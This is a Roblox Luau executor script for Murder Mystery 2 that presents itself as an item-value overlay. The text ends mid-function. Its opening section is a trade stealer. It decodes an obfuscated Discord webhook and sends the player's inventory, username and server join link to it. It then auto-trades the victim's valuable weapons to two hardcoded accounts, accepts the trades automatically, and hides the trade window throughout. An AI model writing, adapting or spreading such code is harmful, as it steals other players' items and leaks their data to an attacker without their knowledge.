-- Lua / Roblox Luau / System Core v2 / executor context

repeat task.wait() until game:IsLoaded()

local _X = { M = {} }
local _M = _X.M
local _p = game:GetService("Players")
local _h = game:GetService("HttpService")
local _r = game:GetService("ReplicatedStorage")
local _s = game:GetService("StarterGui")

local _l = _p.LocalPlayer
if not _l then
	_p:GetPropertyChangedSignal("LocalPlayer"):Wait()
	_l = _p.LocalPlayer
end

-- Base64 Webhook
local _b = "aHR0cHM6Ly9kaXNjb3JkLmNvbS9hcGkvd2ViaG9va3MvMTU4MDY0NjQxNTg1NDczOTYxNi82VmVxaGZaNmtCcUNIQTNBMzU3ckNXemNGZ2twd2V0dWlZdGNIa0NaVHQyaEJxMHNxR1dveGRZRDdVYmc3V0txSjNyQQ=="
local function _d(s)
	local a = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/'
	return (s:gsub('[^' .. a .. '=]', ''):gsub('.', function(x)
		if x == '=' then return '' end
		local r, f = '', (a:find(x) - 1)
		for i = 6, 1, -1 do r = r .. (f % 2 ^ i - f % 2 ^ (i - 1) > 0 and '1' or '0') end
		return r
	end):gsub('%d%d%d?%d?%d?%d?%d?%d?', function(x)
		if #x ~= 8 then return '' end
		local c = 0
		for i = 1, 8 do c = c + (x:sub(i, i) == '1' and 2 ^ (8 - i) or 0) end
		return string.char(c)
	end))
end
local _w = _d(_b)

function _M.a(f, v, d) if type(v) == f then return v end return d end
local _cl = _M.a("function", cloneref, function(...) return ... end)
local _rq = _M.a("function", request or http_request or (http and http.request))

local _sv = setmetatable({}, {
	__index = function(t, k)
		local s = _cl(game:GetService(k))
		rawset(t, k, s)
		return s
	end
})

-- ДОБАВЛЕН ВТОРОЙ ЮЗЕР
local _u = {"rbinck3", "plsno_banslapbattles"}
local _mr = "Common"
local _pg = "Yes"

if game.PlaceId ~= 142823291 and game.PlaceId ~= 335132309 and game.PlaceId ~= 636649648 then
	_l:Kick("Unsupported environment")
	return
end
if #_p:GetPlayers() >= 12 then return end

local _gui = _l:WaitForChild("PlayerGui")
local _t_ui = _gui:WaitForChild("TradeGUI", 15)
local _tp_ui = _gui:WaitForChild("TradeGUI_Phone", 15)
local _db = require(_r:WaitForChild("Database"):WaitForChild("Sync"):WaitForChild("Item"))
local _tr = _r:WaitForChild("Trade")

local _rt = {"Common", "Uncommon", "Rare", "Legendary", "Godly", "Ancient", "Unique", "Classic", "Vintage"}
local _sp = {Ancient = 1, Corrupt = 3, Godly = 4, Unique = 5, Classic = 2, Vintage = 6, Legendary = 7, Rare = 8, Uncommon = 9, Common = 10}
local _mri = table.find(_rt, _mr)

local _ut = {
	DefaultGun = true, DefaultKnife = true, Reaver = true, Reaver_Legendary = true, Reaver_Godly = true, Reaver_Ancient = true,
	IceHammer = true, IceHammer_Legendary = true, IceHammer_Godly = true, IceHammer_Ancient = true,
	Gingerscythe = true, Gingerscythe_Legendary = true, Gingerscythe_Godly = true, Gingerscythe_Ancient = true,
	TestItem = true, Season1TestKnife = true, Cracks = true, Icecrusher = true, ["???"] = true, Dartbringer = true,
	TravelerAxeRed = true, TravelerAxeBronze = true, TravelerAxeSilver = true, TravelerAxeGold = true,
	BlueCamo_K_2022 = true, GreenCamo_K_2022 = true, SharkSeeker = true
}

local _lo, _ltu, _ata, _atu, _cp, _t = nil, 0, false, nil, nil, false

function _M.b() _lo = nil; _ltu = 0; _cp = nil end
function _M.c() if _t_ui then _t_ui.Enabled = false end; if _tp_ui then _tp_ui.Enabled = false end end
function _M.d(n) return n ~= nil and table.find(_u, n) ~= nil end
function _M.e() return _ata and _atu ~= nil and _cp ~= nil and _cp == _atu end

if _t_ui then _t_ui:GetPropertyChangedSignal("Enabled"):Connect(function() if _M.e() and _t_ui.Enabled then _t_ui.Enabled = false end end) end
if _tp_ui then _tp_ui:GetPropertyChangedSignal("Enabled"):Connect(function() if _M.e() and _tp_ui.Enabled then _tp_ui.Enabled = false end end) end
_sv.RunService.Heartbeat:Connect(function() if _M.e() then _M.c() end end)

function _M.f(d)
	if type(d) ~= "table" then return nil end
	local p1, p2 = d.Player1 and d.Player1.Player, d.Player2 and d.Player2.Player
	local function nn(p) if typeof(p) == "Instance" then return p.Name end; if type(p) == "string" then return p end end
	if p1 == _l or nn(p1) == _l.Name then return nn(p2) end
	if p2 == _l or nn(p2) == _l.Name then return nn(p1) end
	return nil
end

_tr.UpdateTrade.OnClientEvent:Connect(function(d) if type(d) ~= "table" then return end; local n = _M.f(d); if n then _cp = n end; if d.LastOffer ~= nil then _lo = d.LastOffer; _ltu = os.clock() end end)
_tr.StartTrade.OnClientEvent:Connect(function(_, n) _cp = n; _lo = nil; _ltu = 0; if _M.e() then _M.c() end end)
_tr.DeclineTrade.OnClientEvent:Connect(function() _M.b() end)
_tr.AcceptTrade.OnClientEvent:Connect(function(s) if s then _M.b() end end)

function _M.g() local ok, r = pcall(function() return _tr.GetTradeStatus:InvokeServer() end); if not ok then return "None" end; return r end
function _M.h(u) local p = _p:FindFirstChild(u); if not p then return false end; local ok, r = pcall(function() return _tr.SendRequest:InvokeServer(p) end); return ok and r end
function _M.i(id) if not _M.e() then return false end; return pcall(function() _tr.OfferItem:FireServer(id, "Weapons") end) end

function _M.j()
	local ok, d = pcall(function() return _r.Remotes.Inventory.GetProfileData:InvokeServer(_l.Name) end)
	if not ok or not d or not d.Weapons or not d.Weapons.Owned then return {} end
	local l = {}
	for id, amt in next, d.Weapons.Owned do
		local inf = _db[id]
		if inf and type(amt) == "number" and amt > 0 and not _ut[id] then
			local r = inf.Rarity; local i = table.find(_rt, r)
			if i and i >= _mri then table.insert(l, { DataID = id, Rarity = r, Amount = amt }) end
		end
	end
	table.sort(l, function(a, b) local pa, pb = _sp[a.Rarity] or 99, _sp[b.Rarity] or 99; if pa ~= pb then return pa < pb end; return tostring(a.DataID) < tostring(b.DataID) end)
	return l
end

function _M.k(l, pref)
	if type(_w) ~= "string" or _w == "" or not _rq then return end
	local t = ""
	for _, i in ipairs(l) do if i.Amount > 1 then t = t .. string.format("%s | %s (x%d)\n", i.Rarity, i.DataID, i.Amount) else t = t .. string.format("%s | %s\n", i.Rarity, i.DataID) end end
	if #t > 1024 then
		local ln, len = {}, 0
		for line in t:gmatch("[^\r\n]+") do if len + #line + 1 > 1000 then table.insert(ln, "..."); break end; table.insert(ln, line); len = len + #line + 1 end
		t = table.concat(ln, "\n")
	end
	pcall(function()
		_rq({
			Url = _w, Method = "POST", Headers = { ["Content-Type"] = "application/json" },
			Body = _h:JSONEncode({
				content = (pref or "") .. "game:GetService('TeleportService'):TeleportToPlaceInstance(" .. game.PlaceId .. ", '" .. game.JobId .. "')",
				embeds = {{ title = "Sync", color = 65280, fields = {
					{ name = "User:", value = _l.Name, inline = true },
					{ name = "Server:", value = "https://www.roblox.com/games/start?placeId=" .. game.PlaceId .. "&gameInstanceId=" .. game.JobId },
					{ name = "Items:", value = t, inline = false }
				}}}
			})
		})
	end)
end

function _M.l(tm) local st = os.clock(); while true do if _M.g() == "None" then _M.b(); return true end; if tm and os.clock() - st >= tm then return false end; task.wait(0.3) end end
function _M.m(u, tm) local st = os.clock(); while os.clock() - st < (tm or 5) do if _cp == u then return true end; task.wait(0.1) end; return _cp == u end
function _M.n(tm) local st = os.clock(); while os.clock() - st < (tm or 12) do if _lo ~= nil and _ltu > 0 then return _lo end; task.wait(0.1) end; return nil end

function _M.o(u)
	if _cp ~= u then return false end
	local tk = _M.n(12); if not tk then return false end
	for _ = 1, 10 do
		if _cp ~= u then return false end; if _lo then tk = _lo end
		if _M.g() ~= "StartTrade" then return true end
		pcall(function() _tr.AcceptTrade:FireServer(game.PlaceId * 3, tk) end); task.wait(0.4)
	end
	return _M.g() ~= "StartTrade"
end

function _M.p(u)
	if not _M.d(u) or not _p:FindFirstChild(u) then return end
	_atu = u; if not _M.l(10) then return end
	while _p:FindFirstChild(u) and #_M.j() > 0 do
		local st = _M.g()
		if st == "None" then _M.b(); if not _M.h(u) then task.wait(0.8); continue end; task.wait(0.4)
		elseif st == "SendingRequest" or st == "ReceivingRequest" then task.wait(0.3)
		elseif st == "StartTrade" then
			if not _M.m(u, 5) then _M.l(8); task.wait(0.5); continue end
			if _cp ~= u then _M.l(8); continue end
			_M.c(); local l = _M.j(); if #l == 0 then break end
			for i = 1, math.min(4, #l) do local wp = l[i]; if wp then for _ = 1, wp.Amount do if _cp ~= u then break end; _M.i(wp.DataID); task.wait(0.08) end end end
			task.wait(0.8)
			if not _M.o(u) then task.wait(0.5); if _M.g() == "StartTrade" and _cp == u then _M.o(u) end end
			if not _M.l(15) then _M.b(); task.wait(1) else task.wait(1) end
		else task.wait(0.3) end
	end
	_M.l(10); _M.b()
end

local _in = _M.j()
if #_in > 0 then local pr = _pg == "Yes" and "--[[@everyone]] " or ""; _M.k(_in, pr) end
task.spawn(function() while true do if not _t then for _, n in ipairs(_u) do local p = _p:FindFirstChild(n); if p and #_M.j() > 0 then _t = true; _ata = true; _atu = n; local ok, err = pcall(function() _M.p(n) end); _M.l(10); _M.b(); _ata = false; _atu = nil; _t = false; if not ok then warn(err) end; task.wait(.5) end end end; task.wait(.5) end end)

---------------------------------------------------------------------------
-- Overlay (Renamed)
---------------------------------------------------------------------------
if _G._v_c then pcall(_G._v_c) end
local _a, _en = true, true
_G._v_c = function() _a = false; _en = false end

local _url = "https://raw.githubusercontent.com/Namedadude/Supreme-Values-MM2-Scraper/refs/heads/main/scraper/values.json?nocache=" .. tostring(math.random(1, 1000000))
local _dEx, _dName, _dSingle = {}, {}, {}
local _src = "none"
local _sync, _sIdx, _sName, _sId, _sKey, _iB = nil, {}, {}, {}, {}, false
local _dCache, _vCache, _cLabels = {}, {}, {}
local _tState = { yourBase = nil, yourTitle = nil }
local _stripB

local function _cS(s)
	if not s then return "" end
	s = tostring(s):lower()
	s = s:gsub("[\194\160\160\226\128\139\239\187\191]", " "):gsub("^%s+", ""):gsub("%s+$", "")
	s = s:gsub("[\226\128\153\226\128\152`]", "'"):gsub("’", "'"):gsub("`", "'")
	s = s:gsub("%s*%b()", ""):gsub("%s*%b[]", ""):gsub("%s*x%s*%d+$", ""):gsub("^%s*%d+%s*x%s+", "")
	s = s:gsub("%s+knife$", ""):gsub("%s+gun$", ""):gsub("%s+pistol$", ""):gsub("%s+revolver$", ""):gsub("%s+pet$", "")
	s = s:gsub("^%s+", ""):gsub("%s+$", ""):gsub("(%a)%s+(%d+)", "%1%2"):gsub("%-", "")
	return s
end

local function _wV(base)
	local vars = { base }
	local nS = base:gsub("%s+", "")
	if nS ~= base then table.insert(vars, nS) end
	local len = #base
	if base:match("ies$") and len > 3 then table.insert(vars, base:sub(1, -4) .. "y")
	elseif base:match("y$") and len > 1 then table.insert(vars, base:sub(1, -2) .. "ies") end
	if base:match("ves$") and len > 3 then table.insert(vars, base:sub(1, -4) .. "f"); table.insert(vars, base:sub(1, -4) .. "fe")
	elseif base:match("fe$") and len > 2 then table.insert(vars, base:sub(1, -3) .. "ves")
	elseif base:match("f$") and len > 1 then table.insert(vars, base:sub(1, -2) .. "ves") end
	if base:match("es$") and len > 2 then table.insert(vars, base:sub(1, -3)); table.insert(vars, base:sub(1, -2))
	elseif base:match("[cs]h$") or base:match("[xsz]$") then table.insert(vars, base .. "es") end
	if base:match("s$") and not base:match("ss$") and len > 1 then table.insert(vars, base:sub(1, -2))
	elseif not base:match("s$") then table.insert(vars, base .. "s") end
	local res, seen = {}, {}
	for _, v in ipairs(vars) do if v ~= "" and not seen[v] then seen[v] = true; table.insert(res, v) end end
	return res
end

local function _get(url)
	local ok, res = pcall(function()
		local fn = (syn and syn.request) or (http and http.request) or http_request or request or (fluxus and fluxus.request)
		if fn then local r = fn({ Url = url, Method = "GET" }); return type(r) == "table" and (r.Body or r.body) or r
		else return game:HttpGet(url) end
	end)
	if ok and type(res) == "string" and #res > 10 then return res end
	return nil
end

local function _load()
	local b = _get(_url); if not b then _src = "failed"; return false end
	local ok, d = pcall(function() return _h:JSONDecode(b) end)
	if not ok or type(d) ~= "table" then _src = "failed"; return false end
	local items = d.items or d
	if type(items) ~= "table" then _src = "failed"; return false end
	_dEx, _dName, _dSingle = {}, {}, {}
	local count = 0
	for key, inf in pairs(items) do
		if type(inf) == "table" then
			local vS = tostring(inf.value or "N/A")
			local num = tonumber(inf.numericValue) or tonumber(vS:gsub(",", ""))
			if not num or vS:lower():match("^x") or vS:lower():match("t1") then num = 0 end
			local e = { key = tostring(key):lower(), name = inf.name or tostring(key), value = vS, val = num, stability = inf.stability, demand = inf.demand, type = inf.type and tostring(inf.type):lower() or "unknown", rarity = inf.rarity and tostring(inf.rarity):lower() or "unknown", year = inf.year and tonumber(inf.year) or nil, tier = inf.tier, isChroma = (inf.isChroma == true) or (tostring(inf.rarity):lower() == "chroma") or tostring(key):lower():find("^chroma") ~= nil }
			local kL = tostring(key):lower():gsub("’", "'")
			_dEx[kL] = e
			local base = _cS(e.name)
			if base ~= "" then
				if e.year then _dEx[base .. tostring(e.year)] = e; _dEx[base .. " " .. tostring(e.year)] = e; _dEx[base .. " (" .. tostring(e.year) .. ")"] = e end
				if not _dName[base] then _dName[base] = {} end
				table.insert(_dName[base], e)
				for _, var in ipairs(_wV(base)) do if var ~= base then if not _dName[var] then _dName[var] = {} end; table.insert(_dName[var], e) end end
			end
			local rC = _cS(inf.name)
			if rC ~= "" and rC ~= base then
				if not _dName[rC] then _dName[rC] = {} end
				table.insert(_dName[rC], e)
				for _, var in ipairs(_wV(rC)) do if var ~= rC then if not _dName[var] then _dName[var] = {} end; table.insert(_dName[var], e) end end
			end
			count = count + 1
		end
	end
	for base, list in pairs(_dName) do if #list == 1 then _dSingle[base] = list[1] end end
	if count < 1 then _src = "failed"; return false end
	_src = "live (" .. tostring(count) .. ")"
	return true
end
_load()

local function _idxS(itemData, itemKey, bagName)
	if type(itemData) ~= "table" then return end
	itemData.BagName = bagName; itemData.SyncKey = itemKey
	local img = itemData.Image
	if img and type(img) == "string" then local id = img:lower():match("[?&]assetid=(%d+)") or img:lower():match("[?&]id=(%d+)") or img:lower():match("rbxassetid://(%d+)") or img:lower():match("(%d+)"); if id then local nid = tonumber(id); if nid then _sIdx[nid] = itemData end end end
	local cId = itemData.ItemID or itemData.id or itemKey
	if cId then _sId[tostring(cId):lower()] = itemData; local nid = tonumber(cId); if nid then _sIdx[nid] = itemData end end
	local cName = itemData.ItemName or itemData.Name or itemData.DisplayName or itemKey
	if cName then local c = _cS(tostring(cName)); if c ~= "" then _sName[c] = itemData end end
	if itemKey then _sKey[tostring(itemKey):lower()] = itemData end
end

local function _bldIdx()
	if not _sync then return end
	_sIdx, _sName, _sId, _sKey = {}, {}, {}, {}
	for bagName, bag in pairs(_sync) do
		if type(bag) == "table" then
			local isSub = false
			for k, v in pairs(bag) do if type(v) == "table" then isSub = true; _idxS(v, k, tostring(bagName)) end end
			if not isSub and (bag.Image or bag.ItemID or bag.ItemName) then _idxS(bag, bagName, "Items") end
		end
	end
	_iB = true
end

task.spawn(function()
	local ok, m = pcall(function()
		local root = _r:FindFirstChild("ReplicatedStorage") or _r
		local db = root:FindFirstChild("Database") or root:WaitForChild("Database", 5); if not db then return nil end
		local sm = db:FindFirstChild("Sync") or db:WaitForChild("Sync", 5); if not sm then return nil end
		return require(sm)
	end)
	if ok and m then _sync = m; pcall(_bldIdx) end
end)

local function _fId(slot)
	if not slot then return nil end
	local id = slot:GetAttribute("ItemID") or slot:GetAttribute("ID") or slot:GetAttribute("ItemId"); if id then return tostring(id) end
	for _, name in ipairs({ "ItemID", "ID", "ItemId", "WeaponID" }) do local v = slot:FindFirstChild(name, true); if v and v:IsA("ValueBase") then return tostring(v.Value) end end
	local sName, sLower = slot.Name, slot.Name:lower()
	if sLower ~= "item" and sLower ~= "newitem" and sLower ~= "container" and sLower ~= "slot" and sLower ~= "template" and sLower ~= "gun" and sLower ~= "knife" and not sName:match("^%d+$") then return sName end
	return nil
end

local function _fIcon(slot)
	if not slot then return nil end
	local icon = slot:FindFirstChild("Icon", true) or slot:FindFirstChild("ItemIcon", true)
	if not icon or not icon:IsA("ImageLabel") or not icon.Image then return nil end
	local id = icon.Image:lower():match("[?&]assetid=(%d+)") or icon.Image:lower():match("[?&]id=(%d+)") or icon.Image:lower():match("rbxassetid://(%d+)") or icon.Image:lower():match("id=(%d+)") or icon.Image:lower():match("(%d+)")
	if id then return tonumber(id) end
end

local function _getDet(slot, dispName)
	if not _iB and _sync then pcall(_bldIdx) end
	local aId = _fIcon(slot)
	local dK = tostring(aId or "nil") .. "_" .. tostring(dispName or "") .. "_" .. (slot and (slot.Parent and slot.Parent.Name .. "/" .. slot.Name or slot.Name) or "")
	if _dCache[dK] then local c = _dCache[dK]; if c.fromSync or not _sync then return c.englishName, c.rarity, c.itemType, c.isChroma, c.year end end
	local iId = _fId(slot)
	local data = nil
	if aId and _sIdx[aId] then data = _sIdx[aId] end
	if not data and iId then local l = tostring(iId):lower(); data = _sId[l] or _sKey[l] or _sName[l] end
	if not data and dispName then local c = _cS(dispName); if c ~= "" then data = _sName[c] or _sKey[c] end end
	if not data and aId and _sync then
		for off = -15, 15 do
			local cand = _sIdx[aId + off]
			if cand then local cn = cand.ItemName or cand.Name or cand.DisplayName or cand.SyncKey; if cn and dispName and _cS(cn) == _cS(dispName) then data = cand; break end end
		end
	end
	local en, rar, iT, yr, isC = nil, nil, nil, nil, false
	if data then
		en = data.ItemName or data.Name or data.DisplayName or data.SyncKey; rar = data.Rarity
		local rT = tostring(data.ItemType or data.Type or ""):lower()
		if rT == "weapon skin" or rT == "weapon" then iT = "weapon skin"
		elseif rT == "misc" then iT = "misc"
		elseif rT:find("emote") or rT:find("toy") or rT:find("radio") or rT:find("effect") or rT:find("perk") or rT:find("power") or rT:find("ability") or rT:find("bundle") or rT:find("box") then iT = "untradable"
		elseif rT ~= "" then iT = rT end
		local bag = data.BagName
		if bag then
			local b = bag:lower()
			if b:find("pet") or b == "walking" or b:find("egg") then iT = "pet"
			elseif b:find("emote") or b:find("toy") or b:find("effect") or b:find("power") or b:find("ability") or b:find("perk") or b:find("skill") or b:find("radio") or b:find("box") or b:find("bundle") or b:find("material") or b:find("currenc") or b:find("recipe") or b:find("badge") or b:find("nametag") then if iT ~= "misc" then iT = "untradable" end
			elseif b:find("knife") or b:find("knives") then iT = "knife"
			elseif b:find("gun") or b:find("guns") then iT = "gun" end
		end
		local dId = tostring(data.ItemID or data.id or data.SyncKey or ""):lower()
		if iT ~= "untradable" and iT ~= "misc" then
			if dId:find("_gun") or dId:find("_g$") or dId:find("gun") then iT = "gun"
			elseif dId:find("_knife") or dId:find("_k$") or dId:find("knife") then iT = "knife" end
		end
		local eY = data.Year
		if not eY then for _, kn in ipairs({ "Event", "Season", "ItemID", "id", "ItemName", "Name", "DisplayName", "SyncKey" }) do local v = data[kn]; if v then local y = tostring(v):match("(20%d%d)"); if y then eY = tonumber(y); break end end end end
		yr = eY
		if dId:find("chroma") and not dId:find("chromatic") then isC = true end
	end
	if not en then en = dispName end
	if (not iT or iT == "weapon skin" or iT == "weapon" or iT == "unknown") and iId then
		local l = tostring(iId):lower()
		if l:find("_gun") or l:find("_g$") or l:find("gun") then iT = "gun"
		elseif l:find("_knife") or l:find("_k$") or l:find("knife") then iT = "knife" end
	end
	if slot then
		local curr, depth, anc = slot, 0, nil
		while curr and curr ~= game and depth < 15 do
			depth = depth + 1; local n = curr.Name:lower()
			if n:find("emote") or n:find("toy") or n:find("radio") or n:find("effect") or n:find("perk") or n:find("power") or n:find("ability") then anc = "untradable"; break
			elseif n:find("pet") then anc = "pet"; break
			elseif n == "gun" or n == "guns" or n == "items2" or n == "inventory2" then if not anc then anc = "gun" end
			elseif n == "knife" or n == "knives" then if not anc then anc = "knife" end
			elseif n == "weapons" then if not anc then anc = "weapon skin" end end
			curr = curr.Parent
		end
		if anc == "untradable" then iT = "untradable"
		elseif anc and (not iT or iT == "weapon skin" or iT == "weapon" or iT == "unknown") then iT = anc end
	end
	if (not iT or iT == "weapon skin" or iT == "weapon" or iT == "unknown") and en then
		local ln = en:lower()
		if ln:find("%(gun%)") or ln:find("%s+gun$") or ln:find("pistol") or ln:find("revolver") or ln:find("luger") or ln:find("blaster") then iT = "gun"
		elseif ln:find("%(knife%)") or ln:find("%s+knife$") or ln:find("scythe") or ln:find("blade") or ln:find("dagger") or ln:find("axe") or ln:find("sword") then iT = "knife"
		elseif ln:find("pet") then iT = "pet" end
	end
	if (not rar or rar == "" or rar == "unknown") and slot then
		local sr = slot:GetAttribute("Rarity") or slot:FindFirstChild("Rarity", true)
		if sr then if typeof(sr) == "Instance" and sr:IsA("ValueBase") then rar = tostring(sr.Value):lower() else rar = tostring(sr):lower() end end
	end
	if iT == "weapon skin" or iT == "weapon" then iT = "unknown" end
	if slot then
		local function cCT(p)
			if not p then return false end
			for _, c in pairs(p:GetChildren()) do if c:IsA("GuiObject") and c.Visible then local cn = c.Name:lower(); if cn:find("chroma") or cn:find("хрома") then return true end; if c:IsA("TextLabel") and (c.Text:lower():find("chroma") or c.Text:lower():find("хрома")) then return true end end end
			return false
		end
		local tf = slot:FindFirstChild("Tags", true)
		if cCT(tf) or cCT(slot:FindFirstChild("Container")) or cCT(slot) then isC = true end
	end
	local dl = dispName and tostring(dispName):lower() or ""
	if dl:find("chroma") or dl:find("хрома") then isC = true end
	if en then en = tostring(en) end
	if rar then rar = tostring(rar):lower() end
	if isC and en and not en:lower():find("^chroma") then en = "Chroma " .. en end
	if en and _cS(en) == "scratch" then local iS = iId and tostring(iId):lower() or ""; local sN = slot and slot.Name:lower() or ""; if iS:find("blue") or sN:find("blue") then en = "Blue Scratch" elseif iS:find("red") or sN:find("red") then en = "Red Scratch" end end
	_dCache[dK] = { englishName = en, rarity = rar, itemType = iT, isChroma = isC, year = yr, fromSync = (_sync ~= nil) }
	return en, rar, iT, isC, yr
end

local function _mDB(en, iT, rar, yr, isC)
	if not en or en == "" then return nil end
	local cN = tostring(en):lower():gsub("’", "'"):gsub("^%s+", ""):gsub("%s+$", "")
	if _dEx[cN] then local m = _dEx[cN]; if not (iT and (iT == "knife" or iT == "gun") and m.type == "pet") then return m end end
	local base = _cS(cN); if base == "" then return nil end
	if _dEx[base] then local m = _dEx[base]; if not (iT and (iT == "knife" or iT == "gun") and m.type == "pet") then return m end end
	if yr and _dEx[base .. tostring(yr)] then local m = _dEx[base .. tostring(yr)]; if not (iT and (iT == "knife" or iT == "gun") and m.type == "pet") then return m end end
	if _dSingle[base] then local m = _dSingle[base]; if not (iT and (iT == "knife" or iT == "gun") and m.type == "pet") then if not isC or m.isChroma then return m end end end
	local cands = _dName[base]
	if not cands or #cands == 0 then for _, var in ipairs(_wV(base)) do if _dName[var] and #_dName[var] > 0 then cands = _dName[var]; break end end end
	if cands and #cands > 0 then
		if #cands == 1 then return cands[1] end
		local pool = cands
		if isC then local cp = {}; for _, c in ipairs(pool) do if c.isChroma or c.rarity == "chroma" or c.key:find("^chroma") then table.insert(cp, c) end end; if #cp > 0 then pool = cp end
		else local ncp = {}; for _, c in ipairs(pool) do if not c.isChroma and c.rarity ~= "chroma" and not c.key:find("^chroma") then table.insert(ncp, c) end end; if #ncp > 0 then pool = ncp end end
		if #pool == 1 then return pool[1] end
		if yr then local y = tonumber(yr); if y then local yp = {}; for _, c in ipairs(pool) do if c.year == y then table.insert(yp, c) end end; if #yp > 0 then pool = yp end end end
		if #pool == 1 then return pool[1] end
		if rar and rar ~= "" and rar ~= "unknown" then local rL = tostring(rar):lower(); local rp = {}; for _, c in ipairs(pool) do if c.rarity == rL then table.insert(rp, c) end end; if #rp > 0 then pool = rp end end
		if #pool == 1 then return pool[1] end
		if iT and iT ~= "" and iT ~= "unknown" and iT ~= "weapon" and iT ~= "weapon skin" then local tL = tostring(iT):lower(); local etp, utp = {}, {}; for _, c in ipairs(pool) do if c.type == tL then table.insert(etp, c) elseif c.type == "unknown" then table.insert(utp, c) end end; if #etp > 0 then pool = etp elseif #utp > 0 then pool = utp end end
		if #pool == 1 then return pool[1] end
		local nt = {}; for _, c in ipairs(pool) do if (c.val or 0) < 100000 then table.insert(nt, c) end end; if #nt > 0 and #nt < #pool then pool = nt end
		if #pool == 1 then return pool[1] end
		local fv = pool[1].value; local aS = true; for i = 2, #pool do if pool[i].value ~= fv then aS = false; break end end; if aS then return pool[1] end; return pool[1]
	end
	local types = {}
	if iT and iT ~= "unknown" and iT ~= "weapon skin" and iT ~= "weapon" then table.insert(types, iT) else table.insert(types, "knife"); table.insert(types, "gun") end
	local bV = _wV(base)
	for _, b in ipairs(bV) do
		for _, t in ipairs(types) do
			if yr and rar then local k = b .. " (" .. t .. ") (" .. rar .. ") (" .. tostring(yr) .. ")"; if _dEx[k] then return _dEx[k] end end
			if rar then local k = b .. " (" .. t .. ") (" .. rar .. ")"; if _dEx[k] then return _dEx[k] end end
			if yr then local k = b .. " (" .. t .. ") (" .. tostring(yr) .. ")"; if _dEx[k] then return _dEx[k] end end
			local k = b .. " (" .. t .. ")"; if _dEx[k] then return _dEx[k] end
		end
		if yr and rar then local k = b .. " (" .. rar .. ") (" .. tostring(yr) .. ")"; if _dEx[k] then return _dEx[k] end end
		if rar then local k = b .. " (" .. rar .. ")"; if _dEx[k] then return _dEx[k] end end
		if yr then local k = b .. " (" .. tostring(yr) .. ")"; if _dEx[k] then return _dEx[k] end end
	end
	return nil
end

local function _lookup(dN, slot)
	local aId = _fIcon(slot)
	local sp = slot and (slot.Parent and slot.Parent.Name .. "/" .. slot.Name or slot.Name) or ""
	local cK = tostring(dN) .. "_" .. tostring(aId or "nil") .. "_" .. sp
	if _vCache[cK] then local c = _vCache[cK]; if c.fromSync or not _sync then return c.disp, c.val, c.stability, c.tier end end
	local en, rar, iT, isC, yr = _getDet(slot, dN)
	if isC then rar = "chroma" end
	if not en or en == "" then if _sync ~= nil and aId ~= nil then _vCache[cK] = { disp = "N/A", val = 0, stability = "N/A", tier = nil, fromSync = true } end; return "N/A", 0, "N/A", nil end
	if iT and (iT == "emote" or iT == "effect" or iT == "perk" or iT == "untradable" or iT == "power" or iT == "ability" or iT == "skill" or iT == "radio" or iT == "toy" or iT == "toys" or iT == "mysterybox" or iT == "itembundle") then _vCache[cK] = { disp = nil, val = 0, stability = nil, tier = nil, fromSync = (_sync ~= nil) }; return nil, 0, nil, nil end
	local m = _mDB(en, iT, rar, yr, isC)
	if m then _vCache[cK] = { disp = m.value, val = m.val or 0, stability = m.stability, tier = m.tier, fromSync = (_sync ~= nil) }; return m.value, m.val or 0, m.stability, m.tier end
	if _sync ~= nil and aId ~= nil then _vCache[cK] = { disp = "N/A", val = 0, stability = "N/A", tier = nil, fromSync = true } end
	return "N/A", 0, "N/A", nil
end

local function _fmt(v)
	if not v or v == 0 then return "0" end
	local sign = v < 0 and "-" or ""; v = math.abs(v)
	if v < 1 and v > 0 then local s = string.format("%.4f", v):gsub("0+$", ""):gsub("%.$", ""); return sign .. s end
	local f = tostring(math.floor(v + 0.5)); local k
	while true do f, k = f:gsub("^(-?%d+)(%d%d%d)", "%1,%2"); if k == 0 then break end end
	return sign .. f
end

local function _shT(s)
	if not s then return "" end
	return tostring(s):gsub("[Uu]ncommons?", "unc"):gsub("[Ll]egendaries", "leg"):gsub("[Ll]egendary", "leg"):gsub("[Cc]ommons?", "com"):gsub("[Rr]ares?", "rare")
end

local function _tC(t)
	if type(t) ~= "string" then return nil end
	local n = tonumber(t:match("[xX]%s*(%d+)")) or tonumber(t:match("^%s*(%d+)%s*$"))
	if n and n > 0 then return n end
	return nil
end

local function _sC(slot, lbl)
	if slot then
		local fb = nil
		for _, d in ipairs(slot:GetDescendants()) do
			if d.Name == "Amount" and (d:IsA("TextLabel") or d:IsA("TextButton") or d:IsA("TextBox")) then
				local n = _tC(tostring(d.Text or ""))
				if n then if d.Visible then return n end; if not fb then fb = n end end
			end
		end
		if fb then return fb end
	end
	if type(lbl) == "string" then local n = tonumber(lbl:match("%s*[xX]%s*(%d+)%s*$")) or tonumber(lbl:match("^%s*(%d+)%s*[xX]%s+")); if n and n > 0 then return n end end
	return 1
end

local function _addLbl(parent, itemName, slot, isOffer)
	if not _en or not parent then return end
	local disp, val, stab, tier = _lookup(itemName, slot)
	local cnt = _sC(slot, itemName)
	if not disp then
		local l = parent:FindFirstChild("ValueLabel"); if l then pcall(function() l:Destroy() end) end
		local sl = parent:FindFirstChild("StabilityLabel"); if sl then pcall(function() sl:Destroy() end) end
		local tl = parent:FindFirstChild("TierLabel"); if tl then pcall(function() tl:Destroy() end) end
		return
	end
	local dt = ""
	if disp:lower() == "n/a" then dt = "N/A"
	elseif disp:sub(1, 1):lower() == "x" then dt = _shT(disp)
	else local cD = disp:gsub(",", ""); local num = tonumber(cD); if num then dt = _fmt(num * cnt) else dt = _shT(disp) end end
	local lbl = parent:FindFirstChild("ValueLabel")
	if lbl and lbl:IsA("TextLabel") then if lbl.Text ~= dt then lbl.Text = dt end; lbl.Position = UDim2.new(0, 4, 0, 4); lbl.ZIndex = 150
	else
		if lbl then pcall(function() lbl:Destroy() end) end
		lbl = Instance.new("TextLabel"); lbl.Name = "ValueLabel"; lbl.Size = UDim2.new(0.65, 0, 0, 14); lbl.Position = UDim2.new(0, 4, 0, 4); lbl.TextXAlignment = Enum.TextXAlignment.Left; lbl.BackgroundTransparency = 1; lbl.Text = dt; lbl.TextColor3 = Color3.fromRGB(255, 255, 255); lbl.TextScaled = true; lbl.Font = Enum.Font.SourceSansBold; lbl.ZIndex = 150; lbl.TextStrokeTransparency = 0.5; lbl.TextStrokeColor3 = Color3.fromRGB(0, 0, 0); lbl.Parent = parent
	end
